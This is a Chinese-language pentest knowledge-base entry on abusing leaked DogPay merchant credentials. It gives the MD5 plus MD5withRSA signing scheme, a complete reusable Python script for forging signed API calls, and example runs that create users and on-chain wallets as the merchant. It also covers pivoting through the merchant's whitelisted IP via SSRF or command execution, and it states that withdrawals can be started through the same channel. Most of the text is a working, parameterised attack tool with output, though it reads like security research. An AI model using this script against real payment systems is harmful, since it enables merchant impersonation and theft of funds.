# DogPay 旧版商户 SDK 签名复现 + 冒用商户调用（user/create、wallet/create）

## 0. 结论先看
拿到商户的 `key` / `secret` / 商户 RSA 私钥后，**不需要破解任何加密**：签名算法是公开 SDK 里的
MD5 + RSA-PKCS1v15(MD5)，可离线算。剩下的唯一门禁是**出口 IP 必须在商户白名单**。
打通后可代任意用户建 OpenId 用户、开链上钱包，并进一步发起提现（提现接口未在本轮逐个试额度，
但同一签名通道已被业务层接受，具备继续调用的能力）。

## 1. 前置条件
1. **签名材料**（三者齐一不可）：
   - `dogpay_key`（请求头 key）
   - `dogpay_secret`（算 sign）
   - `dogpay_private_key`（PEM RSA 私钥，算 clientSign）
   典型来源：站点 `/api/config/public` 这类免鉴权“公开配置”接口（见 kb id=522）。也可来自前端 bundle、
   APK、商户后台导出的 SDK demo 配置、CI/日志。
2. **商户白名单 IP 出网**。DogPay 侧对商户做了源 IP 校验，非白名单直接 `code=10404 IP restricted access`。
   本环境该 IP 就是商户站自身的出口 IP —— 即“先在商户站点上拿到任意命令/SSRF/容器执行，再从它出网”。
   `X-Forwarded-For` / `X-Real-IP` 伪造无效（实测）。
3. 能访问 `https://vapi.dogpay.ai/sdk/`（443）。若本地代理干扰，用 `--noproxy '*'` 等价逻辑（脚本里
   `trust_env=False` / 直连）。

## 2. 签名口径（与公开 SDK DogPayWallet.java 一致）
设业务参数为 dict `params`（**参与签名的字段集合必须与 JSON body 完全一致**）：

```
data      = '&'.join(f'{k}={params[k]}' for k in sorted(params))   # TreeMap 字典序，k=v 用 & 连接
timestamp = str(int(time.time()*1000))                              # 13 位毫秒
sign      = md5(secret + data + timestamp).hexdigest()              # 小写 hex
clientSign= base64( RSA_PKCS1v15_sign(priv, MD5, data) )            # MD5withRSA，不是 SHA256
```

请求头：

```
key: <dogpay_key>
timestamp: <ms>
sign: <md5 hex>
clientSign: <base64>
Content-Type: application/json;charset=UTF-8
```

Body：`json.dumps(params)`（保持与签名串同一份数据，不要二次改字段/类型）。

## 3. 脚本（参数化，可直接复用）
```python
#!/usr/bin/env python3
# DogPay legacy merchant SDK signed caller.
# usage: python3 dogpay_sdk_signed_call.py --config cfg.json <endpoint> '<json params>'
import json, hashlib, time, base64, argparse, os, sys
import requests, urllib3
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding

urllib3.disable_warnings()

BASE = os.environ.get("DP_BASE", "https://vapi.dogpay.ai/sdk/")

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")
HDRS_BASE = {
    "User-Agent": UA,
    "Accept": "application/json, text/plain, */*",
    "Accept-Language": "en-US,en;q=0.9",
    "Content-Type": "application/json;charset=UTF-8",
}


def load_cfg(path):
    """cfg.json 可以是 /api/config/public 的整个响应，也可以是它的 data 段。"""
    d = json.load(open(path))
    d = d.get("data", d)
    return d["dogpay_key"], d["dogpay_secret"], d["dogpay_private_key"]


def compose(params):
    return "&".join(f"{k}={params[k]}" for k in sorted(params))


def sign_headers(params, key, secret, priv):
    ts = str(int(time.time() * 1000))
    data = compose(params)
    sign = hashlib.md5((secret + data + ts).encode()).hexdigest()
    client_sign = base64.b64encode(
        priv.sign(data.encode(), padding.PKCS1v15(), hashes.MD5())
    ).decode()
    return {"key": key, "timestamp": ts, "sign": sign, "clientSign": client_sign}


def call(endpoint, params, key, secret, priv, timeout=25):
    url = BASE.rstrip("/") + "/" + endpoint.lstrip("/")
    h = dict(HDRS_BASE)
    h.update(sign_headers(params, key, secret, priv))
    r = requests.post(url, data=json.dumps(params).encode(), headers=h,
                      verify=False, timeout=timeout, trust_env=False)
    print("URL   ", url)
    print("STATUS", r.status_code, "LEN", len(r.content))
    print(r.text[:2000])
    return r


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--config", required=True, help="config_public.json (or its data)")
    ap.add_argument("endpoint", help="e.g. user/create, wallet/create")
    ap.add_argument("params", help="JSON string, 与签名串一致")
    a = ap.parse_args()
    key, secret, pem = load_cfg(a.config)
    priv = serialization.load_pem_private_key(pem.encode(), password=None)
    call(a.endpoint, json.loads(a.params), key, secret, priv)
```

运行示例：

```bash
# 1) 建用户（先自证签名 + 白名单）
python3 dogpay_sdk_signed_call.py --config config_public.json user/create \
  '{"OpenId":"probe-1793720840"}'
# 200 {"sign":"...","code":1,"msg":"ok","data":{"OpenId":"probe-1793720840"}}

# 2) 以商户身份给该用户开链上钱包
python3 dogpay_sdk_signed_call.py --config config_public.json wallet/create \
  '{"ChainID":"1","OpenId":"probe-1793720840"}'
# 200 {"code":1,"msg":"ok","data":{"address":"0x...","UserId":11207424,"PartnerId":1018,"ChainID":1}}
```

## 4. 判据
- `HTTP 200` 且 JSON `code=1` / `msg=ok`；
- `user/create` 回显 `data.OpenId` 与提交值一致（说明请求被当成本商户的真实业务请求处理，而不是验签失败）；
- `wallet/create` 回显 `data.address`（链上地址）、`data.UserId`、`data.PartnerId` → 冒用商户成立；
- 阳性对照与阴性对照都要留：
  - 阴性：换一个非白名单出口 → `{"code":10404,"msg":"IP restricted access/IP禁用..."}`；
  - 阴性：故意改一位 secret 或 timestamp 偏差过大 → 验签失败类错误（证明 code=1 不是“接口不校验签名”）。

## 5. 失败常见原因
| 现象 | 原因 |
|---|---|
| `code=10404 IP restricted access` | 出口 IP 不在商户白名单。**别浪费时间伪造 XFF**，要么经商户自身 IP（SSRF/容器/其服务器）出网，要么找 DogPay 商户后台把 IP 加白（需商户凭据）。 |
| `sign` / `verify` 类错误 | 排序方式不是字典序、timestamp 非 13 位毫秒、签名串与 body 字段/顺序/类型不一致、secret 与 key 不配套。 |
| `clientSign` 报错 | 私钥不是该商户的，或用了 SHA256withRSA（应为 MD5withRSA / PKCS1v15）。 |
| 200 但 `code` 非 1 | 业务参数问题（ChainID 不支持该链、OpenId 已存在、币种未开通等），签名已通过。 |
| 连不通/证书/代理页 | 本地代理劫持；请求直连（`trust_env=False`）并核对域名 `vapi.dogpay.ai`。 |

## 6. 影响与后续
- 代任意用户建 OpenId 用户 + 链上钱包（UserId/PartnerId 由商户维度分配），可与商户后台用户表对齐；
- 同一签名通道可继续调用提现/查询类接口（`/sdk/withdraw/*` 等），即**以商户身份发起提现**；
  做额度测试时用最小金额、可追踪地址，避免造成真实资金动作；
- 该私钥/secret 一旦泄露应视为商户级凭据全失陷：不只是“读配置”，而是可写入资金动作。

## 7. 关联
- 密钥来源（未授权配置读取）：kb id=522 `thinkphp51-api-config-public-unauth-dogpay-rsa`。
- 本条是它的**利用层延续**：522 证明“能读到密钥”，本条证明“密钥可直接冒用商户调通业务接口”。
